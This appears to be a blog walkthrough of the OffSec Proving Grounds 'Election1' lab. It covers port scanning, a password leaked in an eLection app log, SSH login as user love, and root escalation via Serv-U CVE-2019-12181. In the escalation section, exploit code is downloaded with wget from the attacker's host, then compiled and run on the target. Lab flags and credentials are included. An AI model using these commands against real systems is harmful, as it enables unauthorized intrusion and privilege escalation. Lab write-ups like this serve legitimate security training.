---
layout: post
title: "Offsec Proving Grounds - Election1 Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-16
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, election-app, log-file-creds, serv-u, cve-2019-12181]
img: ""
image_viewer_on: false
image_lazy_loader_on: false
---

IP: 192.168.138.211
Kali: 192.168.45.188

local.txt flag: 8e67155bdad34cce07f2ff3f4447843b
proof.txt flag: 232c2f7c8780b17869873cffecbfe726

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Credentials in application log | HTTP /election/admin/logs/system.log | SSH access as love |
| Serv-U 15.1.6 SUID binary (CVE-2019-12181) | /usr/local/Serv-U/Serv-U | root |

## Findings

**Attack chain:**

1. Nmap → ports 22 (SSH), 80 (HTTP/Apache)
2. robots.txt → `/election`, `/wordpress`, `/admin`, `/user`
3. eLection 2.0 app at `/election/` — candidate "Love" visible
4. `/election/admin/logs/system.log` → `love:P@$$w0rd@123`
5. SSH as love → linPEAS → `/usr/local/Serv-U/Serv-U` SUID root
6. EDB-47009 (CVE-2019-12181) → compiled on target → uid=0 root shell

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.6p1 Ubuntu |
| 80 | HTTP | Apache 2.4.29 (Ubuntu) |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### Web — robots.txt

```
/admin
/wordpress
/user
/election
```

### eLection 2.0 App

Found at `http://election1/election/` — Tripath Projects Web Based Election System.

Credential leak in log file:

```bash
curl -s http://election1/election/admin/logs/system.log
# [20-01-01 00:00:00] Assigned Password for the user love: P@$$w0rd@123
```

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| love | `P@$$w0rd@123` | /election/admin/logs/system.log |

---

## Initial Foothold

```bash
ssh love@192.168.138.211
# password: P@$$w0rd@123
```

---

## Privilege Escalation

### Serv-U 15.1.6 SUID — CVE-2019-12181 (EDB-47009)

linPEAS flagged `/usr/local/Serv-U/Serv-U` with SUID bit set. Also found writable `/usr/local/Serv-U/Scripts/runasroot.sh` (world-writable but requires Serv-U to trigger).

Used the direct SUID exploit instead:

```bash
# On Kali
searchsploit -m 47009
python3 -m http.server 80

# On target
wget http://192.168.45.188/47009.c
gcc 47009.c -o servu
./servu
# uid=0(root)
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
